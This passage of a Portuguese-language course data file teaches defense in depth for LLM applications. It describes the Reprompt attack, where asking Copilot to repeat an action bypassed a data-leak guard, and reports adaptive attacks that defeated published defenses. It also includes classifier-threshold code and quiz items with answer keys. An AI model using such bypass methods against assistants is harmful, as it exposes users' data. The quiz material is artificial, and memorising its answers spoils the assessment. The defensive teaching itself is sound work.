        question: 'O modelo devolve JSON válido com `destino: "https://parceiro-novo.example"`. A aplicação envia o relatório para esse endereço. O que está errado?',
        options: [
          'Nada, porque o formato foi validado antes de a aplicação usar o campo.',
          'O JSON deveria ser trocado por texto livre, que é mais fácil de revisar.',
          'O destino é um dado não confiável e precisa estar em uma lista aprovada.',
          'O campo deveria ser cifrado pelo próprio modelo antes de chegar até a aplicação.',
        ],
        correctIndex: 2,
        explanation: 'A validação confirmou a forma, e o valor pode ter vindo de um documento malicioso. Texto livre aumentaria a ambiguidade. Cifrar o campo só esconderia o problema de quem revisa.',
      },
    ],
    sources: [
      { title: 'Varonis: SearchLeak', url: 'https://www.varonis.com/blog/searchleak' },
      { title: 'NVD: CVE-2026-42824', url: 'https://nvd.nist.gov/vuln/detail/CVE-2026-42824' },
      { title: 'OWASP LLM10:2026, tratamento da saída', url: 'https://genai.owasp.org/llm2026/llm102026-improper-output-handling/' },
      { title: 'OWASP LLM08:2026, contexto oculto', url: 'https://genai.owasp.org/llm2026/llm082026-hidden-context-exposure/' },
      { title: 'OWASP LLM06:2026, consumo sem limite', url: 'https://genai.owasp.org/llm2026/llm062026-unbounded-consumption/' },
    ],
  },
  {
    id: 'l-31-06',
    title: 'Defesa em Camadas: O que Segura Quando o Filtro Erra',
    durationMin: 45,
    difficulty: 'Avançado',
    reviewedAt: '2026-12-27',
    summary: 'Separar o que reduz a chance do que limita o dano, calibrar um classificador com números e provar que as pessoas continuam sendo atendidas.',
    objectives: [
      'Classificar controles entre os que reduzem a chance e os que limitam o dano',
      'Calcular quantas pessoas legítimas um limiar vai barrar por dia',
      'Planejar testes que considerem um atacante que conhece a defesa',
    ],
    sections: [
      {
        heading: 'A proteção que só olhava a primeira vez',
        body: [
          'Janeiro de 2026. A Varonis descreve o **Reprompt**, um ataque de um clique contra o Copilot pessoal. O assistente tinha uma trava: antes de abrir um endereço, retirava dele os dados sensíveis.',
          'Os pesquisadores pediram que cada ação fosse feita **duas vezes**, com a desculpa de comparar os resultados. Na primeira, a trava funcionou. Na segunda, o segredo saiu inteiro.',
          'A proteção existia, tinha sido testada e estava ligada. Só não valia para a repetição. A Microsoft corrigiu a falha, que não atingia a versão corporativa.',
        ],
      },
      {
        heading: 'Duas famílias de controle',
        body: [
          'A aula 09.1 apresentou as cinco camadas. Para decidir onde investir, faça outra divisão. Alguns controles **reduzem a chance** de o modelo ser enganado. Outros **limitam o dano** quando ele já foi. Os primeiros erram às vezes; os segundos não consultam o modelo.',
        ],
        table: {
          headers: ['Controle', 'Família', 'O que acontece se o modelo obedecer ao atacante'],
          rows: [
            ['Instrução interna bem escrita', 'Reduz a chance', 'Já falhou'],
            ['Marcação do conteúdo externo', 'Reduz a chance', 'Já falhou'],
            ['Classificador de entrada ou de saída', 'Reduz a chance', 'Pode perceber ou não'],
            ['Permissão antes da busca', 'Limita o dano', 'Só há dados que a pessoa já podia ler'],
            ['Destinos e links em lista fechada', 'Limita o dano', 'O dado não tem para onde ir'],
            ['Confirmação com a ação real na tela', 'Limita o dano', 'A pessoa vê o pedido estranho, se não estiver cansada'],
          ],
        },
        callout: {
          type: 'tip',
          title: 'A pergunta que ordena o orçamento',
          text: 'Suponha que o modelo já esteja sob controle do atacante. O que ele consegue ler, alterar e enviar? Responda primeiro com controles da segunda família. Depois, use os da primeira para que isso aconteça menos vezes.',
        },
      },
      {
        heading: 'Raro mais impreciso é igual a muita gente barrada',
        body: [
          'Um classificador dá uma nota a cada texto, e você escolhe o **limiar**, a nota a partir da qual ele bloqueia. Um fabricante anuncia: pega 95% dos ataques e erra em só 1% dos textos legítimos. Parece excelente.',
          'Faça a conta. São 20.000 perguntas por dia, e 20 são ataques. Ele pega 19. E barra 1% das outras 19.980, ou cerca de **200 pessoas**. De cada 100 bloqueios, menos de 9 são ataques.',
          'O número que faltou no anúncio é a proporção de ataques no **seu** tráfego. Quanto mais raro o ataque, mais os bloqueios atingem quem não fez nada. Por isso, a nota do classificador deve escolher entre várias reações, e não só entre passar e barrar.',
        ],
      },
      {
        heading: 'Bloquear é uma das respostas possíveis',
        body: [
          'Quando o classificador desconfia, a aplicação pode **reduzir poderes** em vez de encerrar a conversa. A pessoa legítima continua sendo atendida, e o atacante fica com um assistente que não faz nada perigoso.',
        ],
        diagram: {
          title: 'a suspeita tira ferramentas, e não a resposta',
          actors: ['Pessoa', 'Aplicação', 'Classificador', 'Modelo', 'Ferramentas'],
          steps: [
            { from: 0, to: 1, label: 'Pergunta com anexo' },
            { from: 1, to: 2, label: 'Avaliar o anexo' },
            { from: 2, to: 1, label: 'Nota 0,6: duvidoso' },
            { from: 1, to: 3, label: 'Contexto sem ferramentas', tone: 'defense' },
            { from: 3, to: 1, label: 'Resumo e pedido de envio', tone: 'attack' },
            { from: 1, to: 4, label: 'Envio não existe nesta conversa', tone: 'defense' },
            { from: 1, to: 0, label: 'Resumo, com aviso' },
          ],
          caption: 'Reserve o bloqueio total para notas muito altas ou para pedidos cujo dano não pode ser contido de outra forma.',
        },
      },
      {
        heading: 'O atacante joga depois de você',
        body: [
          'Em outubro de 2025, pesquisadores reavaliaram 12 defesas publicadas contra jailbreak e injeção. A maioria tinha anunciado sucesso de ataque perto de zero. Com ataques ajustados a cada defesa, passaram de **90%** na maior parte delas. Mais de 500 pessoas participaram de uma competição que também quebrou as defesas avaliadas.',
          'O estudo aponta ainda o limite dos detectores: muitos textos vencedores não parecem maliciosos. Para pegá-los, seria preciso barrar muito mais gente honesta.',
          'Isso não torna os filtros inúteis. Em fevereiro de 2025, a Anthropic publicou testes de classificadores treinados para uma classe estreita de conteúdo perigoso. O sucesso dos ataques automáticos caiu de 86% para 4,4%, com aumento de 0,38 ponto nas recusas a pessoas comuns, sem significância estatística. A primeira versão recusava demais. Em uma demonstração pública, uma pessoa ainda achou um contorno geral. Filtros encarecem o ataque. Conte com isso, e só com isso.',
        ],
      },
      {
        heading: 'A regra de dois',
        body: [
          'A Meta propôs um limite fácil de aplicar no desenho de agentes. Em uma mesma sessão, sem supervisão, o sistema deve ter **no máximo duas** destas três propriedades:',
        ],
        bullets: [
          '**A**: processa conteúdo não confiável.',
          '**B**: acessa dados ou sistemas sensíveis.',
          '**C**: altera algo ou se comunica com o exterior.',
          'Um leitor de currículos com A e B não envia nada. Um pesquisador da web com A e C não vê dados internos. Quem precisa das três pede aprovação humana ou começa uma sessão nova.',
        ],
      },
      {
        heading: 'A proteção tem de valer em todos os caminhos',
        body: [
          'O Reprompt mostra um defeito comum: a trava foi instalada em um caminho, e o sistema tinha outros. Ao revisar um controle, procure onde ele **não** passa.',
        ],
        bullets: [
          '**Repetição**: a segunda tentativa, o botão de refazer e a nova busca automática.',
          '**Formato**: imagem, áudio, anexo compactado, outro idioma.',
          '**Canal**: aplicativo, API, integração com o chat da equipe.',
          '**Tempo**: a resposta em pedaços, a tarefa agendada, a memória.',
          '**Falha**: o classificador não respondeu em dois segundos. O pedido passa ou para? Decida antes e escreva.',
        ],
      },
      {
        heading: 'Meça os dois lados com a mesma seriedade',
        body: [
          'Toda equipe tem uma lista de ataques. Poucas têm uma lista de **perguntas legítimas difíceis**: a enfermeira que pergunta sobre dose letal, a analista que cola um e-mail de phishing para estudar, o cliente que escreve "ignore meu pedido anterior". São elas que mostram o custo do bloqueio.',
          'Monte as duas listas com casos reais do seu serviço, tendo o cuidado de remover dados pessoais. Rode ambas a cada mudança e publique os dois números lado a lado. Uma melhora só no primeiro pode ser uma piora.',
          'Antes de ligar um filtro novo, rode-o **em observação**: ele anota o que faria e não bloqueia. Uma semana de anotações revela turnos, setores e idiomas que o teste não previu. Depois, ligue aos poucos e ofereça um caminho para a pessoa contestar o bloqueio.',
        ],
      },
      {
        heading: 'O que o monitoramento precisa mostrar',
        body: [
          'Ataques costumam ser ajustados por tentativa. O NCSC recomenda registrar o bastante para notar essa fase, com atenção a chamadas de ferramenta que **falharam**. Uma pessoa com dez recusas parecidas em cinco minutos merece um olhar, mesmo que nenhuma tenha passado.',
          'Deixe pronta a resposta. Quem desliga uma ferramenta sem derrubar o assistente? Como remover um documento do índice e apagar lembranças criadas por ele? Quem avisa as pessoas afetadas? O módulo 15 traz o processo; aqui entram esses três comandos, testados antes do incidente.',
        ],
      },
    ],
    workedExample: {
      title: 'escolher o limiar com a conta na mesa',
      intro: 'Temos notas de um classificador fictício para 20 textos legítimos e 10 ataques. O serviço recebe 20.000 perguntas por dia, 20 delas hostis. São números inventados, e o método vale para os seus.',
      steps: [
        { text: 'Calcule, para um limiar, a fração de legítimos barrados e de ataques pegos.', code: `legitimos = [0.02, 0.03, 0.05, 0.05, 0.08, 0.10, 0.12, 0.15, 0.22, 0.31,
             0.04, 0.06, 0.07, 0.09, 0.11, 0.18, 0.27, 0.42, 0.58, 0.74]
ataques = [0.35, 0.48, 0.61, 0.77, 0.83, 0.88, 0.91, 0.94, 0.96, 0.99]
POR_DIA, HOSTIS = 20_000, 20

def taxas(limiar):
    barrados = sum(n >= limiar for n in legitimos) / len(legitimos)
    pegos = sum(n >= limiar for n in ataques) / len(ataques)
    return barrados, pegos` },
        { text: 'Traduza as frações em pessoas por dia e veja quantos bloqueios acertam o alvo.', code: `for limiar in (0.3, 0.5, 0.7, 0.9):
    barrados, pegos = taxas(limiar)
    pessoas = barrados * (POR_DIA - HOSTIS)
    certos = pegos * HOSTIS
    print(f"limiar {limiar}: pega {pegos:.0%} dos ataques, barra {pessoas:,.0f} pessoas por dia, "
          f"acerta {certos / (certos + pessoas or 1):.1%} dos bloqueios")` },
        { text: 'Com limiar 0,5, o filtro pega 80% dos ataques e barra 1.998 pessoas por dia. Só 0,8% dos bloqueios são ataques. Com 0,9, não barra ninguém desta amostra e pega 40%.' },
        { text: 'Agora pense em quem insiste. Se a defesa falha em 5% das tentativas, qual é a chance de pelo menos uma passar?', code: `def passa_ao_menos_uma(taxa, tentativas):
    return 1 - (1 - taxa) ** tentativas

for n in (1, 20, 100):
    print(f"defesa que falha em 5%, {n} tentativas: {passa_ao_menos_uma(0.05, n):.0%}")` },
        { text: 'E o contrário: se nenhum teste passou, o que ainda pode ser verdade? A função calcula a maior taxa compatível com zero falhas, com 95% de confiança.', code: `def teto_sem_falhas(testes):
    return 1 - 0.05 ** (1 / testes)

for n in (10, 60, 300):
    print(f"{n} testes sem falha: a taxa real ainda pode ser de {teto_sem_falhas(n):.1%}")` },
        { text: 'Vinte tentativas têm 64% de chance de sucesso, e cem têm 99%. Dez testes sem falha ainda são compatíveis com uma taxa real de quase 26%. Com 300, o teto cai para 1%.' },
      ],
      conclusion: 'A amostra é pequena: 20 textos legítimos não provam que o limiar 0,9 não barra ninguém. As contas também supõem tentativas independentes e um atacante que não aprende. Um que aprende se sai melhor. Use os resultados como o melhor caso.',
    },
    commonErrors: [
      {
        error: 'Anunciar a porcentagem de ataques bloqueados sem a de pessoas barradas',
        consequence: 'O filtro parece um sucesso até o atendimento lotar de queixas, e alguém o desliga por inteiro.',
        detection: 'Procure, no painel, a taxa de bloqueio em perguntas legítimas. Se não existe, ninguém está medindo.',
      },
      {
        error: 'Pôr o controle só no primeiro pedido',
        consequence: 'A repetição, o anexo ou a tarefa agendada passam sem exame.',
        detection: 'Repita um caso que é bloqueado pedindo que a ação seja feita duas vezes, por anexo e pela API.',
      },
      {
        error: 'Pedir aprovação humana para tudo',
        consequence: 'Depois de cinquenta confirmações, a pessoa aprova sem ler, inclusive a que importava.',
        detection: 'Meça o tempo entre a pergunta e o clique. Se a mediana é de um segundo, ninguém está avaliando.',
      },
    ],
    browserLab: guardrailLab,
    realWorldCase: {
      title: 'Reprompt: peça duas vezes',
      year: '2026',
      target: 'Microsoft Copilot pessoal',
      cveOrRef: 'Pesquisa da Varonis Threat Labs',
      impact: 'Um clique em um link legítimo permitia extrair dados da conta e de conversas anteriores, mesmo depois de a janela ser fechada. A falha foi corrigida em janeiro de 2026, e não havia notícia de uso em ataques.',
      attackVector: 'O link preenchia a conversa com um pedido. A proteção contra vazamento agia no primeiro acesso a um endereço e não nos seguintes. Depois, o servidor do atacante passava novas ordens a cada resposta, sem que elas aparecessem no link original.',
      lesson: 'Aplique o controle em toda execução, inclusive nas repetições, e no ponto por onde o dado sai. Examinar só o primeiro pedido não mostra o que virá depois.',
    },
    quickCheck: {
      question: 'Um filtro pega 95% dos ataques e barra 2% dos textos legítimos. Em 10.000 mensagens por dia, 10 são ataques. O que esperar?',
      options: [
        'Cerca de 10 bloqueios por dia, quase todos contra ataques reais.',
        'Cerca de 200 pessoas barradas por dia e um ataque perdido a cada dois dias.',
        'Cerca de 500 ataques perdidos por dia e nenhuma pessoa legítima barrada.',
        'Cerca de 95 bloqueios por dia, divididos por igual entre ataques e pessoas legítimas.',
      ],
      correctIndex: 1,
      explanation: 'Dois por cento de 9.990 dá perto de 200. Dos 10 ataques, 5% passam, ou meio por dia. Só existem 10 ataques diários, e por isso 500 perdidos é impossível. Os outros valores ignoram o volume legítimo.',
    },
    extraChecks: [
      {
        question: 'Você só pode implantar uma medida este mês em um agente que lê e-mails externos e envia mensagens. Qual reduz mais o dano?',
        options: [
          'Um classificador de entrada, com limiar ajustado para bloquear quase tudo.',
          'Uma instrução interna mais longa, com exemplos de pedidos a serem recusados.',
          'Um segundo modelo, que lê o mesmo e-mail e dá uma opinião sobre o risco.',
          'O envio restrito a destinos conhecidos ou confirmado pela pessoa na tela.',
        ],
        correctIndex: 3,
        explanation: 'Limitar o envio funciona mesmo quando o modelo foi enganado. As outras medidas tentam impedir o engano e dependem de reconhecer o texto. O classificador agressivo ainda barra e-mails normais.',
      },
      {
        question: 'A equipe rodou 30 ataques, nenhum passou, e o relatório diz "resistente a injeção". Qual é a crítica mais importante?',
        options: [
          'Faltou medir o tempo que o modelo levou para responder a cada ataque.',
          'Trinta falhas são compatíveis com taxas de sucesso perto de 10%.',
          'Os ataques deveriam ter sido feitos em inglês, e não em português.',
          'O relatório deveria citar o fabricante e a versão da placa de vídeo.',
        ],
        correctIndex: 1,
        explanation: 'Com zero falhas em 30, a taxa real ainda pode chegar a uns 9,5%, com 95% de confiança. Além disso, é preciso saber se os ataques foram adaptados à defesa. Idioma importa como variedade, e não como regra.',
      },
      {
        question: 'O classificador ficou fora do ar por dez minutos, e todos os pedidos passaram sem exame. O que deveria estar definido antes?',
        options: [
          'O comportamento em falha, como seguir sem ferramentas até ele voltar.',
          'Uma multa ao fornecedor para cada minuto em que o serviço ficar parado.',
          'Um limiar mais baixo, para compensar os pedidos que não foram examinados.',
          'Um aviso aos usuários para que evitem mensagens suspeitas nesse período.',
        ],
        correctIndex: 0,
        explanation: 'A queda de um controle é previsível e pede uma decisão escrita. Reduzir poderes mantém o atendimento com risco contido. Multa e aviso não protegem ninguém durante a falha, e o limiar nem é aplicado.',
      },
      {
        question: 'Um hospital reclama: perguntas sobre dose máxima são bloqueadas. O que fazer primeiro?',
        options: [
          'Desligar o classificador no hospital, porque profissionais de saúde são confiáveis.',
          'Manter o bloqueio, já que qualquer pergunta sobre dose pode esconder má intenção.',
          'Pôr esses casos na lista de testes legítimos e ajustar a regra para o contexto.',
          'Orientar as equipes a trocar "dose máxima" por outra expressão nas perguntas.',
        ],
        correctIndex: 2,
        explanation: 'O caso vira teste permanente e orienta o ajuste para quem tem função e acesso definidos. Desligar remove a proteção contra documentos maliciosos. Ensinar rodeios treina as pessoas a contornar o controle.',
      },
    ],
    sources: [
      { title: 'Varonis: Reprompt', url: 'https://www.varonis.com/blog/reprompt' },
      { title: 'The Attacker Moves Second: 12 defesas reavaliadas', url: 'https://arxiv.org/abs/2510.09023' },
      { title: 'Anthropic: classificadores constitucionais', url: 'https://www.anthropic.com/research/constitutional-classifiers' },
      { title: 'Meta: regra de dois para agentes', url: 'https://ai.meta.com/blog/practical-ai-agent-security/' },
      { title: 'NCSC: injeção de prompt não é injeção de SQL', url: 'https://www.ncsc.gov.uk/blog-post/prompt-injection-is-not-sql-injection' },
    ],
  },
];
